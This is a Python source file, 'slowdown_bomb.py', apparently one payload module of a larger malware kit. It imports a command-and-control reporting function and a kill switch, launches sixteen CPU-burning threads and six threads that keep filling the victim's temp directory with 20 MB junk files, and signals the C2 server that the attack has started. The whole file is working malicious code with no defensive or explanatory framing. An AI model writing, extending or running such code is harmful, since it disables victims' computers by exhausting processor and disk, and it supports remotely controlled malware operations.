# slowdown_bomb.py
import sys
import threading
import time
import os
from pathlib import Path
from payloads.core_utils import SYSTEM, report_to_c2

def cpu_burn():
    while True:
        _ = [x**2 for x in range(20000000)]

def disk_trash():
    temp_dir = Path.home() / "AppData" / "Local" / "Temp" if SYSTEM == "windows" else Path("/tmp")
    i = 0
    while True:
        try:
            trash_file = temp_dir / f"trash_{i}.bin"
            with open(trash_file, "wb") as f:
                f.write(os.urandom(20 * 1024 * 1024))  # 20MB junk
            i += 1
        except:
            time.sleep(2)

def slow_down():
    print("[SLOWDOWN] Starting resource abuse...")
    report_to_c2({"event": "slowdown_started"})

    for _ in range(16):
        t = threading.Thread(target=cpu_burn, daemon=True)
        t.start()
    for _ in range(6):
        t = threading.Thread(target=disk_trash, daemon=True)
        t.start()
    while True:
        time.sleep(3600)

def run_slowdown():
    from payloads.killswitch import check_kill_switch
    if check_kill_switch():
        sys.exit(0)
    slow_down()

if __name__ == "__main__":
    run_slowdown()